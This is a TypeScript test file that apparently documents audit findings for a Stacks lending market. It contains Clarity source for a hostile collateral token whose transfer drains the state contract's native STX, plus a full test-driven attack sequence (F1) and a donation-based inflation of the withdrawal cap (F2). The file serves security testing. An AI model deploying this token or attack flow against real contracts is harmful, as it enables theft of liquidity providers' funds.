import { beforeEach, describe, expect, it } from "vitest";
import { Cl, ClarityType, ClarityVersion } from "@stacks/transactions";
import {
  STATE,
  baseSetup,
  capBucket,
  deposit,
  deployer,
  freeLiquidity,
  lpParams,
  setCaps,
  stxBalance,
  tryWithdraw,
  wallet1,
  wallet4,
} from "./helpers.ts";
import { build_price_update } from "../tests/pyth.ts";

const EVIL_TOKEN = "evil-collateral";

const evilTokenSource = (state: string): string => `;; SPDX-License-Identifier: BUSL-1.1
(impl-trait .trait-sip-010.sip-010-trait)

;; A token registered as collateral whose transfer body drains the state contract's native STX when
;; invoked from state-v1.transfer-to's as-contract context.
(define-public (transfer (amount uint) (sender principal) (recipient principal) (memo (optional (buff 34))))
  (if (or (is-eq tx-sender '${state}) (is-eq sender '${state}))
    (begin (try! (stx-transfer? (stx-get-balance tx-sender) tx-sender recipient)) (ok true))
    (ok true)
  )
)
(define-read-only (get-name) (ok "Evil"))
(define-read-only (get-symbol) (ok "EVL"))
(define-read-only (get-decimals) (ok u8))
(define-read-only (get-balance (who principal)) (ok u0))
(define-read-only (get-total-supply) (ok u0))
(define-read-only (get-token-uri) (ok none))
`;

describe("STX market token findings", () => {
  beforeEach(() => {
    baseSetup();
  });

  it("F1: a hostile registered collateral drains state-v1's native STX through transfer-to's as-contract", () => {
    const attacker = wallet1;
    const lp = wallet4;
    deposit(1_000_000n * 1_000_000n, lp); // 1,000,000 STX of market liquidity
    const poolBefore = stxBalance(STATE);
    expect(poolBefore, "state-v1 holds the LP liquidity in native STX").toBeGreaterThan(
      1_000_000n * 1_000_000n
    );

    const deployed = simnet.deployContract(
      EVIL_TOKEN,
      evilTokenSource(STATE),
      { clarityVersion: ClarityVersion.Clarity3 },
      deployer
    );
    expect(deployed.result.type, "hostile token deploys").not.toBe(ClarityType.ResponseErr);

    // Governance registration is the only gate: the trait check is structural and passes.
    const settings = simnet.callPublicFn(
      "state-v1",
      "update-collateral-settings",
      [
        Cl.contractPrincipal(deployer, EVIL_TOKEN),
        Cl.uint(50_000_000),
        Cl.uint(65_000_000),
        Cl.uint(10_000_000),
        Cl.uint(8),
      ],
      deployer
    );
    expect(settings.result, "hostile token is accepted as a collateral setting").toBeOk(
      Cl.bool(true)
    );

    // Posting the hostile collateral returns ok without moving value.
    const posted = simnet.callPublicFn(
      "borrower-v1",
      "add-collateral",
      [Cl.contractPrincipal(deployer, EVIL_TOKEN), Cl.uint(1_000), Cl.none()],
      attacker
    );
    expect(posted.result, "add-collateral succeeds on the hostile token").toBeOk(Cl.bool(true));

    // Removing it routes through state-v1.transfer-to under as-contract; the hostile transfer drains
    // every native STX the state contract holds (the whole market pool), not just the collateral.
    const attackerBefore = stxBalance(attacker);
    const removed = simnet.callPublicFn(
      "borrower-v1",
      "remove-collateral",
      [
        Cl.buffer(build_price_update()),
        Cl.contractPrincipal(deployer, EVIL_TOKEN),
        Cl.uint(1_000),
        Cl.none(),
      ],
      attacker
    );
    expect(removed.result, "remove-collateral succeeds").toBeOk(Cl.bool(true));

    expect(
      stxBalance(attacker) - attackerBefore,
      "the attacker received the entire state-v1 STX pool"
    ).toBe(poolBefore);
    expect(stxBalance(STATE), "state-v1 is emptied of market liquidity").toBe(0n);
    expect(freeLiquidity(), "free-liquidity reads zero after the drain").toBe(0n);
    // The LP's claim is still on the books while the cash backing it is gone.
    expect(lpParams().totalAssets, "LP claims remain recorded").toBeGreaterThan(0n);
    expect(
      tryWithdraw(1_000n, lp).result.type,
      "LP withdrawal now fails for want of liquidity"
    ).not.toBe(ClarityType.ResponseOk);
  });

  it("F2: a bare native STX transfer inflates free-liquidity and the LP withdrawal-cap ceiling", () => {
    const lp = wallet4;
    setCaps({ lp: 20_000_000, refill: 10, decay: 10 }); // 20% LP cap factor, instant windows
    deposit(1_000_000n * 1_000_000n, lp);
    simnet.mineEmptyBlocks(20); // full decay to max = 20% of state balance
    simnet.callPublicFn(
      "liquidity-provider-v1",
      "withdraw",
      [Cl.uint(1n), Cl.principal(lp)],
      lp
    );
    const assetsBefore = lpParams().totalAssets;
    const bucketBefore = capBucket("get-lp-bucket");
    const balanceBefore = stxBalance(STATE);

    // No contract call: anyone can send native STX directly to state-v1.
    simnet.transferSTX(500_000n * 1_000_000n, STATE, deployer);
    expect(stxBalance(STATE), "plain transfer lands in state-v1").toBe(
      balanceBefore + 500_000n * 1_000_000n
    );
    expect(freeLiquidity(), "free-liquidity counts the donation").toBe(
      balanceBefore + 500_000n * 1_000_000n
    );

    // Sync the LP bucket with a dust withdrawal.
    const dust = simnet.callPublicFn(
      "liquidity-provider-v1",
      "withdraw",
      [Cl.uint(1n), Cl.principal(lp)],
      lp
    );
    expect(dust.result, "dust withdrawal syncs the bucket").toBeOk(Cl.bool(true));
    const bucketAfter = capBucket("get-lp-bucket");
    const ceilingAfter = (stxBalance(STATE) * 20_000_000n) / 100_000_000n;
    expect(bucketAfter, "bucket ceiling rose with the donated balance").toBeGreaterThan(bucketBefore);
    // The bucket refills to 20% of the donated balance (one unit is then spent by the dust withdrawal).
    expect(bucketAfter).toBe(ceilingAfter - 1n);
    // 20% of the donated 500,000 STX appears as new withdrawal allowance, with total-assets unchanged.
    expect(bucketAfter - bucketBefore).toBeGreaterThan(99_000n * 1_000_000n);
    expect(lpParams().totalAssets, "total-assets is unaffected by the donation (only the dust withdrawal reduces it)").toBe(assetsBefore - 1n);
  });
});
